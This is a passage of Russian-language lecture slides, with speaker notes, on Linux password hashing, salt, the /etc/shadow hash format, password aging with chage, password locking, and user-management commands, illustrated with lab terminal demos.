  { head: '+ соль из /etc/shadow', sub: 'из сохранённой строки' },
  { head: 'Односторонняя функция', fill: 'dark', sub: 'та же, с теми же\nпараметрами' },
  { head: 'Сравнение строк', sub: 'совпало → вход разрешён\nиначе – отказ' },
]" />

<v-click>

<div class="grid grid-cols-2 gap-3 mt-3 text-xs">
<div class="p-2 border-l-4 border-amber-500 bg-amber-500/10">
<b>Односторонняя функция:</b> вычисление хеша пароля выполняется эффективно, восстановление пароля
по хешу возможно только перебором. Система <b>не хранит пароль в открытом виде</b> –
только хеш и параметры его вычисления.
</div>
<div class="p-2 border-l-4 border-sky-500 bg-sky-500/10">
<b>Хеширование – это не шифрование:</b> ключа «расшифровки пароля» не существует. Современные 
хеш-функции намеренно проектируются <b>медленными</b> и/или <b>требовательными к памяти</b>: 
типичная проверка введённого пароля, выполняющаяся несколько раз (до введения правильного пароля), 
занимает доли секунды, в то время как массовый перебор становится нереализуемым.
</div>
</div>

</v-click>

<Refs ids="man-crypt morris-thompson" />

<!--
Принцип из работы Морриса и Томпсона: вместо пароля хранится результат односторонней
функции. Верхняя схема – установка пароля: к паролю добавляется случайная соль,
медленная функция даёт строку-verifier в /etc/shadow. Нижняя – вход: введённый
кандидат хешируется с солью, извлечённой из сохранённой строки, и строки сравниваются.
Пароль в открытом виде не хранится нигде и не передаётся дальше модуля проверки.
Подчеркнуть два отличия от «обычного» хеша: намеренная медленность (стоимость
перебора) и соль (следующий слайд). И это не шифрование: обратной операции нет.
-->

---

# Соль: открытая случайная добавка к паролю

<div>

**Соль** – случайная строка, которую генерируют **при каждой установке пароля**
и присоединяют к нему перед хешированием; хранится **открыто** в той же строке
`/etc/shadow`, что и хеш: `hash = f(пароль, соль)`.

</div>

<div class="grid grid-cols-3 gap-3 mt-3 text-xs">
<div class="p-3 border border-slate-400/40 rounded">
<b>Скрывает совпадения</b><br/>
одинаковые пароли дают <b>разные</b> хеши – у двух пользователей, на двух системах,
для одного и того же пароля. По хешам из украденного <code>/etc/shadow</code> не видно, 
чьи пароли совпадают.
</div>
<div class="p-3 border border-slate-400/40 rounded">
<b>Обесценивает предвычисления</b><br/>
словарь «пароль → хеш» (радужные таблицы) пришлось бы считать <b>для каждой соли
заново</b>; заготовить таблицы на все соли – непрактично.
</div>
<div class="p-3 border border-slate-400/40 rounded">
<b>Умножает работу перебора</b><br/>
перебор паролей сразу по всем N записям невозможен – у каждой записи
своя соль, следовательно, работа атакующего растёт с количеством записей.
</div>
</div>

<v-click>

<div class="mt-3 p-2 border-l-4 border-red-500 bg-red-500/10 text-xs">
<b>Что соль не делает:</b> соль не замедляет перебор <b>одной</b> конкретной
записи – слабый пароль соль не спасёт. Против атаки перебором требуется 
использовать медленную функцию и выбрать качественные пароли.
</div>

</v-click>

<v-click>

<HistoryNote class="mt-2" label="Исторический экскурс · 1979">
Механизм соли ввели Моррис и Томпсон: 12 бит «умножают на 4096» работу по проверке одного варианта пароля сразу по всей базе хешей
(подбор отдельной записи соль не усложняет), а составление заранее подготовленных словарей хешей «становится непрактичным».
Соль yescrypt в примерах этой лекции – 22 символа base64 (128 бит).
</HistoryNote>

</v-click>

<Refs ids="morris-thompson man-crypt" />

<!--
Детальный разбор механизма соли. Определение: случайная строка, генерируется при
каждой установке пароля, хранится открыто рядом с хешем; хеш – функция пары
(пароль, соль). Три эффекта: скрывает совпадения паролей (между пользователями,
системами и во времени), обесценивает предвычисленные таблицы (на каждую соль –
отдельная таблица), умножает работу словарного перебора по базе на число различных
солей. Явно проговорить ограничение: соль открыта, перебор одной записи она не
замедляет – это задача медленной функции и качества пароля. Исторические числа –
из работы 1979 г.; современная соль yescrypt – 22 символа base64.
-->

---

# Эволюция алгоритмов: стоимость перебора против роста мощностей

<br/>

<Timeline height="11em" :items="[
  { year: '1979', head: 'DES-crypt', text: '25 итераций DES; соль 12 бит; пароль ≤ 8 символов. crypt(5): «не использовать»' },
  { year: '1994 · $1$', head: 'MD5-crypt', text: 'П.-Х. Камп, FreeBSD: снял лимит длины пароля; стоимость фиксирована – устарел' },
  { year: '1997 · $2a$', head: 'bcrypt', text: 'Провос и Мазьер, OpenBSD 2.1 (статья USENIX 1999): параметр стоимости растёт вместе с «железом»; с 2014 г. – префикс $2b$' },
  { year: '2007 · $5$ $6$', head: 'SHA-crypt', text: 'У. Дреппер, glibc: SHA-256/512, параметр rounds; по умолчанию в Ubuntu 8.10–21.10' },
  { year: '2009 · 2015', head: 'scrypt · Argon2', text: 'память как второй ресурс защиты – против GPU и спецустройств; Argon2 – победитель конкурса PHC (RFC 9106)' },
  { year: 'сегодня · $y$', head: 'yescrypt', text: 'развитие scrypt: стоимость по процессору и памяти; по умолчанию в Debian 11+, Fedora 35+, Ubuntu 22.04+', hot: true },
]" />

<br/>

<div class="grid grid-cols-[1.3fr_1fr] gap-3 mt-2 text-xs">
<div class="p-2 border-l-4 border-amber-500 bg-amber-500/10">
<b>Каждый следующий алгоритм – ответ на удешевление перебора:</b> быстрые реализации
DES, GPGPU, специализированные устройства. Идентификатор <code>$id$</code> в начале хеша
(см. следующий слайд) позволяет старым и новым форматам сосуществовать в одном файле;
тип хеша обновляется при очередной смене пароля – так Ubuntu перешла с SHA-512-crypt
(<code>$6$</code>) на yescrypt в 22.04 LTS без сброса паролей.<br/><br/>
Статусы по <DebianMan p="crypt(5)" pkg="libcrypt-dev" />: yescrypt – «рекомендуется», SHA-crypt – «допустимо»,
DES/MD5 – «не использовать».
</div>
<div class="p-2 border border-slate-400/40 rounded">
<b>Отечественные дистрибутивы:</b> хеши на ГОСТ Р 34.11-2012 «Стрибог» –
<code>$gy$</code> (gost-yescrypt, «допустимо, где требуется ГОСТ»); в Astra Linux
по умолчанию – <code>$gost12512hash$</code>.
</div>
</div>

<Refs ids="morris-thompson md5crypt bcrypt scrypt-percival rfc9106 man-crypt ubuntu-hash astra-gost-hash" />

<!--
Логика эволюции: алгоритм должен делать перебор дорогим, а мощности растут – поэтому
DES-crypt (1979, фиксированные 25 итераций и пароль до 8 символов) сменяется
MD5-crypt (1994, снял ограничение длины, но фиксированная стоимость со временем стала
слишком дешёвой), затем bcrypt – первый с настраиваемым параметром стоимости
(«растёт вместе с железом»): появился в OpenBSD 2.1 в 1997 г., формально описан на
USENIX в 1999-м. SHA-crypt (2007–2008, параметр rounds) – умолчание многих Linux,
в Ubuntu – с 8.10 по 21.10. Следующий шаг – память как ресурс защиты: scrypt
(Персиваль, 2009) и Argon2 (победитель Password Hashing Competition 2015; RFC 9106,
вариант Argon2id) дороги не только по процессору, но и по памяти – против GPU и
специализированных устройств. yescrypt развивает scrypt; умолчание Debian 11+,
Fedora 35+, Ubuntu 22.04+ – то есть и нашей Ubuntu Server 26.04. Префикс $id$
позволяет форматам сосуществовать: старый хеш проверяется по-старому, новый пароль
хешируется по-новому – миграция при очередной смене пароля. Контраст для кругозора:
Windows LM/NT-хеши соли не имели вовсе (базу SAM защищали правами доступа и
шифрованием); слабость LM публично показал L0phtCrack (1997). PBKDF2 (RFC 2898, 2000)
используется в macOS (SALTED-SHA512-PBKDF2). Для ГИС с требованиями ГОСТ-криптографии –
gost-yescrypt $gy$; Astra Linux по умолчанию использует $gost12512hash$.
-->

---

# Формат хеша в `/etc/shadow`: самодостаточная строка

<div>

Второе поле `/etc/shadow` – строка **modular crypt format** (<DebianMan p="crypt(5)" pkg="libcrypt-dev" />):
поля разделены `$`, первым располагается **идентификатор алгоритма**. Строка пользователя
`bob` с демонстрационного сервера:

</div>

<FieldRecord class="mt-3" sep="" size="0.9rem"
  :fields="[
    { t: '$y$', hot: true, label: 'идентификатор алгоритма: yescrypt' },
    { t: 'j9T$', label: 'параметры стоимости' },
    { t: 'qqeJEuQm2uJ6Baz8ciP2l0$', label: 'соль хранится в открытом виде' },
    { t: 'vZvVYUhndF7wNaEi…', label: 'результат функции (43 символа)' },
  ]"
/>

<div class="grid grid-cols-2 gap-3 mt-3 text-xs">
<div class="p-3 border border-slate-400/40 rounded">
<b>Строка самодостаточна:</b> алгоритм, параметры и соль хранятся вместе с хешем,
поэтому проверка не зависит от внешней конфигурации – а в одном файле могут жить
записи разных лет и алгоритмов.
</div>
<div class="p-3 border border-slate-400/40 rounded">
<b>Длина результата фиксирована</b> для данного алгоритма (yescrypt – 43 символа
base64): по длине строки нельзя судить о длине пароля. Разделители и состав полей
зависят от алгоритма – у bcrypt и SHA-crypt формат свой.
</div>
</div>

<div class="mt-2 text-xs opacity-70">
Пример SHA-512-crypt с явным параметром: <code>$6$rounds=100000$CourseSalt$&lt;86 символов&gt;</code>;
применяемый к новым паролям алгоритм задают PAM (лекция 3) или <code>ENCRYPT_METHOD</code>
в <code>login.defs</code> (раздел 3.4).
</div>

<Refs ids="man-crypt man-shadow" />

<!--
Разбор строки bob по полям: $y$ – yescrypt; j9T – закодированные параметры стоимости;
соль 22 символа; результат фиксированной длины 43 символа. Два следствия
самодостаточности: проверка не требует внешней конфигурации, и файл может содержать
хеши разных алгоритмов одновременно – поэтому смена умолчания (например, на
gost-yescrypt) не требует массового сброса паролей: записи мигрируют при очередной
смене. Фиксированная длина результата не выдаёт длину пароля. Формат – соглашение
libxcrypt (modular crypt format), у отдельных алгоритмов свои разделители.
-->

---

# Демо 05: хеш верного пароля совпадает с хранимым в `/etc/shadow`

<div class="grid grid-cols-[1.35fr_1fr] gap-4 mt-3 items-start">
<div>

<TerminalCapture src="captures/05-password-hashing.txt" section="1" title="demo 05 · mkpasswd пересчитывает хеш bob" fontSize="0.47rem">
  <TCallout :line="2" :col="5" :span="73" :n="1" />
  <TCallout :line="4" :col="28" :span="29" :n="2" />
  <TCallout :line="5" :col="1" :span="73" :n="3" />
  <TCallout :line="7" :col="60" :span="12" :n="4" />
  <TCallout :line="8" :col="31" :span="43" :n="5" />
</TerminalCapture>

</div>
<div class="p-3 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем демонстрацию:</b>
<div class="mt-1 space-y-1.5">
<div><span class="co-ball">1</span> хранимая строка <code>bob</code>: алгоритм, параметры, соль, хеш</div>
<div><span class="co-ball">2</span> <code>mkpasswd</code> получает <b>ту же соль</b> с параметрами (<code>-S</code>)</div>
<div><span class="co-ball">3</span> верный пароль воспроизводит строку <b>символ в символ</b></div>
<div><span class="co-ball">4</span> кандидат, отличающийся одним символом…</div>
<div><span class="co-ball">5</span> …даёт совершенно другой результат</div>
</div>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10">
<b>Вывод:</b> проверка пароля – это пересчёт с сохранённой солью и сравнение строк;
именно так поступает механизм входа. Обратите внимание: чтобы прочитать хеш, 
понадобились права root (раздел 3.2).
</div>

</v-click>

<SrcRef>
См. <code>demos/05-password-hashing.sh</code>; <code>mkpasswd</code> – из пакета whois.
Пароль пользователя bob в примере: <code>Lab-Demo-42!</code>.
</SrcRef>

<!--
Демонстрация принципа проверки: mkpasswd с солью из /etc/shadow и верным паролем
воспроизводит хранимую строку символ в символ; пароль, отличающийся одним символом,
даёт совершенно другую строку (лавинный эффект). Это в точности алгоритм login:
пересчитать и сравнить. Подчеркнуть, что хеш пришлось читать с правами root –
права 0640 из раздела 3.2 работают. Пароль Lab-Demo-42! – публичный, учебный;
реальные пароли не передают аргументами командной строки (видны в списке процессов).
-->

---

# Демо 05: хеши пароля без соли совпадают

<div class="grid grid-cols-2 gap-4 mt-3 items-start">
<div>

<TerminalCapture src="captures/05-password-hashing.txt" section="2" title="demo 05 · «голый» хеш – соли нет" fontSize="0.47rem">
  <TCallout :line="2" :col="1" :span="64" :n="1" />
  <TCallout :line="4" :col="1" :span="64" :n="2" />
</TerminalCapture>

</div>
<div>

<TerminalCapture src="captures/05-password-hashing.txt" section="4" title="demo 05 · фиксированная соль" fontSize="0.47rem">
  <TCallout :line="2" :col="1" :span="73" :n="3" />
  <TCallout :line="4" :col="1" :span="73" :n="4" />
</TerminalCapture>

</div>
</div>

<div class="mt-2 p-3 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем вывод:</b>
<div class="grid grid-cols-2 gap-x-6 gap-y-1.5 mt-1">
<div><span class="co-ball">1</span> <code>sha256sum</code> – быстрый хеш без соли…</div>
<div><span class="co-ball">3</span> yescrypt с <b>фиксированной</b> солью (<code>-S</code>)…</div>
<div><span class="co-ball">2</span> …тот же пароль – буквально <b>тот же хеш</b></div>
<div><span class="co-ball">4</span> …детерминирован так же: строки совпадают</div>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10">
<b>Вывод:</b> хеш пароля – значение детерминированной хеш-функции от <code>пароль||соль</code>. Нет соли (или соль
общая) и одинаковые пароли дают одинаковые записи: по украденной базе сразу видны
совпадения, а один предвычисленный словарь работает против всей базы.<br/><br/>
Однако детерминизм не недостаток – именно он делает проверку пароля возможной; случайной должна быть соль.
</div>

</v-click>

<SrcRef>
См. <code>demos/05-password-hashing.sh</code>.
</SrcRef>

<!--
Левый терминал – хеширование без соли (sha256sum как модель): два вычисления одного
пароля дают буквально одинаковый результат; то же будет у двух пользователей с
совпадающими паролями. Правый – yescrypt с фиксированной солью: функция столь же
детерминирована. Важно повернуть вывод правильно: детерминизм – не дефект, без него
проверка пароля была бы невозможна (демо выше); дефект – отсутствие или повторное
использование соли, при котором совпадения паролей видны по базе, а предвычисленный
словарь работает против всех записей сразу.
-->

---

# Демо 05: случайная соль маскирует одинаковые пароли

<div class="grid grid-cols-[1.4fr_1fr] gap-4 mt-3 items-start">
<div>

<TerminalCapture src="captures/05-password-hashing.txt" section="3" title="demo 05 · у bob и alice одинаковый пароль" fontSize="0.47rem">
  <TCallout :line="2" :col="12" :span="22" :n="1" />
  <TCallout :line="3" :col="14" :span="22" :n="2" />
  <TCallout :line="6" :col="8" :span="22" :n="3" />
  <TCallout :line="9" :col="8" :span="22" :n="4" />
</TerminalCapture>

</div>
<div class="p-3 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем демонстрацию:</b>
<div class="mt-1 space-y-1.5">
<div><span class="co-ball">1</span> соль <code>bob</code>…</div>
<div><span class="co-ball">2</span> …и соль <code>alice</code> различаются – хеши <b>не совпадают</b>, хотя пароль один</div>
<div><span class="co-ball">3</span> <code>mkpasswd</code> без <code>-S</code> генерирует новую случайную соль…</div>
<div><span class="co-ball">4</span> …каждый вызов – другая соль и другой хеш</div>
</div>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10">
<b>Вывод:</b> случайная соль при каждой установке пароля скрывает совпадения:
по <code>/etc/shadow</code> непросто определить, что у <code>bob</code> и <code>alice</code>
один пароль.
</div>

</v-click>

<SrcRef>
См. <code>demos/05-password-hashing.sh</code>.
</SrcRef>

<!--
Кульминация пары демо: у bob и alice настоящие пароли совпадают (так настроен стенд),
но соли разные – и строки в /etc/shadow не совпадают; mkpasswd без -S каждый раз
генерирует свежую соль и даёт новый verifier. Все эти строки равноправны: любая из
них корректно проверяет тот же пароль, потому что соль читается из самой строки.
Связать с таблицей предыдущих слайдов: соль скрывает совпадения и обесценивает
предвычисления, но перебор одной записи не замедляет.
-->

---
layout: section
---

# 3. Парольная аутентификация

<SectionTOC prefix="3" :current="4" :items="[
  'Исторический экскурс',
  'Теневой файл паролей <code>/etc/shadow</code> и групп <code>/etc/gshadow</code>',
  'Хеширование пароля',
  'Парольная политика',
]" />

---

# Парольная политика: поля устаревания и `login.defs`

<div>

Классическая схема Unix задаёт политику **в самой записи**: поля 3–8 `/etc/shadow`
(устаревание, aging) управляются командой <Man p="chage(1)" />; умолчания для
**новых** записей задаёт <Man p="login.defs(5)" />.

</div>

<div class="grid grid-cols-[1.25fr_1fr] gap-4 mt-2 items-start">
<div>

<div class="t-table text-xs">

| chage | Поле | login.defs | Смысл |
|---|---|---|---|
| `-d` | 3 lstchg | – | день последней смены; `0` – сменить пароль при следующем входе |
| `-m` | 4 min | `PASS_MIN_DAYS` | менять пароль не чаще, чем раз в N дней |
| `-M` | 5 max | `PASS_MAX_DAYS` | пароль требует смены через N дней |
| `-W` | 6 warn | `PASS_WARN_AGE` | предупреждать за N дней до истечения срока действия пароля |
| `-I` | 7 inact | – | блокировать вход через N дней после истечения срока действия пароля |
| `-E` | 8 expire | – | **абсолютная дата** блокировки учётной записи |

</div>

```text
последняя смена ──(+max)──► пароль истёк ──(+inact)──► вход блокируется
                   предупреждение за warn дней ▲
блокировка учётной записи (-E) – отдельная календарная дата
```

</div>
<div>

<TerminalCapture src="captures/06-password-policy.txt" section="3" title="Ubuntu Server 26.04 · умолчания login.defs" fontSize="0.4rem">
  <TCallout :line="2" :col="17" :span="5" :n="1" />
  <TCallout :line="5" :col="16" :span="8" :n="2" />
</TerminalCapture>

<div class="text-xs opacity-70 mt-1">
<span class="co-ball">1</span> 99999 дней – смена фактически не требуется ·<br/>
<span class="co-ball">2</span> здесь же – алгоритм хеширования для shadow-утилит (раздел 3.3)
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-sky-500 bg-sky-500/10 text-xs">
<b>Границы классической схемы:</b> поля shadow управляют только <b>сроками</b>.
Сложность пароля, запрет повторов, блокировка после неудачных попыток – реализуются 
средствами подсистемы PAM (лекция 3).
</div>

</v-click>

</div>
</div>

<Refs ids="man-chage man-logindefs man-shadow" />

<!--
Что настраивается классическими средствами: только жизненный цикл пароля и записи.
Поля 3–8 /etc/shadow per-запись, команда chage; таблица сопоставляет ключи chage,
поля и умолчания login.defs (действуют на создаваемые записи; PASS_* и ENCRYPT_METHOD).
min/max/warn/inact – интервалы в днях, отсчитываемые от последней смены; expire –
календарная дата, не сдвигается сменой пароля. chage -d 0 – классический приём
«сменить пароль при первом входе». Явно обозначить границу: состав и сложность
пароля, история, счётчики неудач – не здесь, а в PAM (лекция 3), чтобы не создавать
ложного ощущения полноты классической политики.
-->

---

# Демо 06: управление устареванием с помощью `chage`

<div class="grid grid-cols-2 gap-4 mt-3 items-start">
<div>

<TerminalCapture src="captures/06-password-policy.txt" section="1" title="demo 06 · до: политика по умолчанию" fontSize="0.45rem">
  <TCallout :line="2" :col="33" :span="15" :n="1" />
  <TCallout :line="4" :col="1" :span="70" :n="2" />
  <TCallout :line="8" :col="59" :span="5" :rows="3" :n="3" />
</TerminalCapture>

</div>
<div>

<TerminalCapture src="captures/06-password-policy.txt" section="2" title="demo 06 · после chage" fontSize="0.45rem">
  <TCallout :line="1" :col="9" :span="35" :n="4" />
  <TCallout :line="3" :col="39" :span="15" :n="5" />
  <TCallout :line="6" :col="59" :span="12" :n="6" />
  <TCallout :line="8" :col="59" :span="12" :n="7" />
</TerminalCapture>

</div>
</div>

<div class="mt-2 p-3 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем демонстрацию:</b>
<div class="grid grid-cols-2 gap-x-6 gap-y-1.5 mt-1">
<div><span class="co-ball">1</span> умолчания в записи: <code>0:99999:7</code> и пустые inact/expire</div>
<div><span class="co-ball">4</span> одна команда задаёт все интервалы и дату истечения</div>
<div><span class="co-ball">2</span> <code>chage -l</code> переводит дни в даты: день 20774 – Nov 17, 2026</div>
<div><span class="co-ball">5</span> поля 4–8 заполнены: <code>1:90:7:14:21183</code></div>
<div><span class="co-ball">3</span> поля 4–6 записи: <code>0</code>, <code>99999</code> («never») и <code>7</code></div>
<div><span class="co-ball">6</span> истечение пароля – вычислено: смена + 90 дней</div>
<div></div>
<div><span class="co-ball">7</span> истечение записи – дата из <code>-E</code></div>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10">
<b>Вывод:</b> политика хранится в самой записи <code>/etc/shadow</code> в днях от начала
эпохи; даты «password expires» и «password inactive» – производные от дня последней
смены, а срок учётной записи – независимая календарная дата.
</div>

</v-click>

<SrcRef>
См. <code>demos/06-password-policy.sh</code>. День 20774 – 17.11.2026; 21183 – 31.12.2027.
</SrcRef>

<!--
Слева – состояние сразу после установки пароля: 0:99999:7, chage -l показывает never.
Справа – одна команда chage задаёт min=1, max=90, warn=7, inact=14 и expire=2027-12-31;
в записи появляются 1:90:7:14:21183, а chage -l показывает вычисленные даты: истечение
пароля = последняя смена + 90, неактивность + 14, истечение записи – абсолютное.
Подчеркнуть, что сами интервалы смена пароля не переписывает – сдвигаются только
вычисляемые даты (от нового дня последней смены).
-->

---

# Блокировка пароля: `!` перед хешем

<div class="grid grid-cols-2 gap-4">
<div>

**Блокировка пароля** – <code>passwd&nbsp;-l</code> (или `usermod -L`) дописывает `!`
**перед** хешем; строка перестаёт быть допустимым результатом `crypt`, и совпадение
при проверке невозможно – вход по паролю закрыт.

- хеш после `!` **сохраняется**: `passwd -u` (`usermod -U`) возвращает прежний пароль;
- `passwd -S` показывает состояние: `P` – пароль задан, `L` – заблокирован,
  `NP` – пароль не задан;
- то же для групп: `gpasswd -R` добавляет `!` в `/etc/gshadow`, `gpasswd -r` очищает
  поле пароля группы.

</div>
<div>

<div class="p-3 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Блокировка пароля ≠ блокировка учётной записи:</b> закрыт только <b>парольный</b>
метод входа. Вход по ключу SSH или иным методам, определённым средствами PAM, продолжит работать. 
Полная блокировка учётной записи выполняется с помощью установления срока записи в прошлом: 
<code>chage -E 0</code> (поле 8), снятие – <code>chage -E -1</code>.
</div>

<v-click>

<div class="mt-2 p-3 border-l-4 border-red-500 bg-red-500/10 text-xs">
<b>Пустое поле 2:</b> пароль <b>не требуется</b>. Такое
состояние создаёт <code>passwd -d</code> («удалить пароль») – и при опции
<code>nullok</code> у <code>pam_unix</code> (умолчание Ubuntu) вход происходит
<b>без запроса пароля</b>. Пустых полей в <code>/etc/shadow</code> быть не должно.
</div>

</v-click>

</div>
</div>

<v-click>

<div class="mt-3 p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs">
<b>Сводка значений поля 2</b> (<Man p="shadow(5)" />): <i>хеш</i> – вход по паролю;
<code>!хеш</code> – заблокирован, обратимо; <code>!</code> / <code>*</code> – пароль
не задан, вход по паролю невозможен; <i>пусто</i> – вход без пароля.
</div>

</v-click>

<Refs ids="man-passwd1 man-shadow man-gpasswd man-chage" />

<!--
Механика блокировки: passwd -l дописывает восклицательный знак перед хешем – строка
больше не является допустимым результатом crypt, поэтому никакой введённый пароль не
даст совпадения. Блокировка обратима: хеш сохранён, passwd -u убирает префикс.
Статусы passwd -S: P/L/NP. Для групп аналогично: gpasswd -R ставит '!', gpasswd -r
удаляет пароль группы (пустое поле – у группы это безопасно: пусто означает «пароля
нет», вход только членам). Две важные оговорки: (1) блокировка пароля не трогает
другие методы аутентификации – для полной блокировки используется срок учётной
записи chage -E 0; (2) пустое поле пароля противоположно блокировке – с nullok у
pam_unix это вход вовсе без пароля; демонстрация – следующий слайд.
-->

---

# Демо 06: блокировка и пустое поле пароля

<div class="grid grid-cols-2 gap-4 mt-3 items-start">
<div>

<TerminalCapture src="captures/06-password-policy.txt" section="4" title="demo 06 · passwd -l: «!» перед хешем" fontSize="0.45rem">
  <TCallout :line="4" :col="7" :span="74" :n="1" />
  <TCallout :line="6" :col="7" :span="1" :n="2" />
  <TCallout :line="9" :col="1" :span="26" :n="3" />
  <TCallout :line="13" :col="7" :span="1" :n="4" />
</TerminalCapture>

</div>
<div>

<TerminalCapture src="captures/06-password-policy.txt" section="5" title="demo 06 · passwd -d: пароль не требуется" fontSize="0.45rem">
  <TCallout :line="2" :col="7" :span="1" :n="5" />
  <TCallout :line="5" :col="1" :span="26" :n="6" />
  <TCallout :line="9" :col="6" :span="2" :n="7" />
  <TCallout :line="11" :col="1" :span="50" :n="8" />
</TerminalCapture>

</div>
</div>

<div class="mt-2 p-3 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем вывод:</b>
<div class="grid grid-cols-2 gap-x-6 gap-y-1.5 mt-1">
<div><span class="co-ball">1</span> <code>!</code> перед хешем <code>alice</code>; хеш сохранён</div>
<div><span class="co-ball">5</span> у <code>carol</code> пароль не задан (<code>!</code>): вход по паролю невозможен</div>
<div><span class="co-ball">2</span> <code>passwd -S</code>: состояние <code>L</code> (locked)</div>
<div><span class="co-ball">6</span> пароль запрошен – и отвергнут: предъявить нечего</div>
<div><span class="co-ball">3</span> даже <b>верный</b> пароль отвергнут</div>
<div><span class="co-ball">7</span> <code>passwd -d</code> оставил поле <b>пустым</b></div>
<div><span class="co-ball">4</span> <code>passwd -u</code> вернул прежний пароль: <code>P</code></div>
<div><span class="co-ball">8</span> <code>su</code> пустил <b>без запроса пароля</b> (<code>nullok</code>)</div>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-red-500 bg-red-500/10">
<b>Вывод:</b> <code>!</code> и <i>пусто</i> – противоположные состояния; <code>!</code> 
используется для блокировки входа без пароля. Пустые поля хешей в <code>/etc/shadow</code> 
должны быть заменены на <code>!</code>.
</div>

</v-click>

<SrcRef>
См. <code>demos/06-password-policy.sh</code>.
</SrcRef>

<!--
Слева блокировка: passwd -l добавил «!» перед хешем alice, passwd -S показывает L,
su с верным паролем – Authentication failure; passwd -u возвращает прежний пароль
без повторного ввода. Справа пустое поле: у carol изначально «!» (пароль не задан,
вход по паролю невозможен – su спрашивает пароль и отказывает), но passwd -d делает
поле пустым – и su пускает вовсе без запроса пароля, потому что в common-auth Ubuntu
у pam_unix включён nullok. Завершить правилом аудита: пустых вторых полей в shadow
быть не должно – одна строка awk находит их все.
-->

---

# Демо 06: пароль группы и `/etc/gshadow`

<div class="grid grid-cols-[1.3fr_1fr] gap-4 mt-3 items-start">
<div>

<TerminalCapture src="captures/06-password-policy.txt" section="6" title="demo 06 · newgrp: членство против пароля группы" fontSize="0.55rem">
  <TCallout :line="2" :col="9" :span="1" :n="1" />
  <TCallout :line="3" :col="7" :span="27" :n="2" />
  <TCallout :line="6" :col="1" :span="7" :n="3" />
  <TCallout :line="10" :col="1" :span="5" :n="4" />
  <TCallout :line="13" :col="1" :span="25" :n="5" />
</TerminalCapture>

</div>
<div class="p-3 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем вывод:</b>
<div class="mt-1 space-y-1.5">
<div><span class="co-ball">1</span> <code>!</code> – пароль группы <code>project</code> не задан (по умолчанию в Ubuntu)</div>
<div><span class="co-ball">2</span> у <code>audit</code> пароль группы задан – в поле 2 хеш (записал <Man p="gpasswd(1)" />)</div>
<div><span class="co-ball">3</span> членство достаточно: <code>newgrp</code> сменил первичную группу <code>bob</code> без пароля</div>
<div><span class="co-ball">4</span> <code>bob</code> – не член <code>audit</code>, но, предъявив пароль группы, сделал её первичной</div>
<div><span class="co-ball">5</span> не-члену <code>carol</code> пароль неизвестен – отказ</div>
</div>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10">
<b>Вывод:</b> с <code>!</code> в <code>/etc/gshadow</code> группа доступна только
членам – это безопасное умолчание. Пароль группы – <b>общий секрет</b>: он открыл
<code>audit</code> не-члену <code>bob</code> и откроет любому, кто его узнал, –
на практике вместо этого пользователя добавляют в группу (раздел 2.3).
</div>

</v-click>

<SrcRef>
См. <code>demos/06-password-policy.sh</code>. Пароль группы <code>audit</code>
в примере: <code>Audit-Demo-7!</code>.
</SrcRef>

<!--
Замыкает раздел: поле 2 /etc/gshadow в действии. «!» у project – пароль группы не
задан: newgrp для члена (bob) работает без пароля, меняя первичную группу процесса.
У audit пароль задан (хеш записан gpasswd/chgpasswd): newgrp по верному паролю
впускает даже не-члена – bob сделал audit своей первичной группой; carol пароля
не знает – permission denied. Пароль группы – общий секрет: его нельзя выдать
одному и отозвать у другого, поэтому практика – членство вместо пароля группы.
gpasswd -R/-r из предыдущего слайда управляют этим полем.
-->

---
layout: section
---

# 4. Управление пользователями

<SectionTOC prefix="4" :current="1" :items="[
  'Создание, изменение и удаление записей',
  'Умолчания для новых учётных записей',
  'Окружение пользователя',
]" />

<!--
Раздел связывает уже изученные файлы учётных записей (разделы 2–3) с практикой
администрирования: какими командами заводят и правят записи, какие умолчания
определяют свойства новой учётной записи и где именно задаётся окружение
пользователя.
-->

---

# Учётные записи: создание, изменение, удаление

<div>

Управление учётными записями осуществляется посредством утилит пакета **passwd**,
которые вносят соответствующие изменения в файлы `/etc/passwd`, `/etc/shadow`, 
`/etc/group`, `/etc/gshadow` согласованно и <br/>безопасно – блокируя файлы на время редактирования.

</div>

<div class="t-table text-xs mt-1">

| Команда | Действие | Ключевые опции |
|---|---|---|
| <Man p="useradd(8)" /> | создать запись | `-m` создать домашнюю директорию и скопировать skel<br/>`-G` вторичные группы<br/>`-s` оболочка<br/>`-r` системная (UID < `UID_MIN`)<br/>`-D` показать/изменить умолчания |
| <Man p="usermod(8)" /> | изменить запись | `-aG` **добавить** во вторичные группы (без `-a` – заменить!)<br/>`-g` сменить первичную группу<br/>`-L`/`-U` заблокировать/снять блокировку<br/>`-l` переименовать<br/>`-s` сменить оболочку |
| <Man p="userdel(8)" /> | удалить запись | `-r` удалить домашнюю директорию и почтовый ящик |

</div>

<div class="grid grid-cols-2 gap-2 mt-1 text-xs">
<div class="px-2 py-1 border-l-4 border-amber-500 bg-amber-500/10">
<b>Подвох <code>usermod -G</code>:</b> без <code>-a</code> ключ <code>-G</code>
<b>замещает</b> весь список вторичных групп – пользователь теряет членство в 
прежних группах (например, в <code>sudo</code>). Для добавления пользователя в группу 
необходимо использовать <code>usermod -aG &lt;group&gt; &lt;user&gt;</code>.
</div>
<div class="px-2 py-1 border-l-4 border-sky-500 bg-sky-500/10">
<b>Высокоуровневая обёртка:</b> в Debian/Ubuntu для удобства создания субъектов 
рекомендуется использовать <DebianMan p="adduser(8)" /> / <DebianMan p="addgroup(8)" pkg="adduser" /> – 
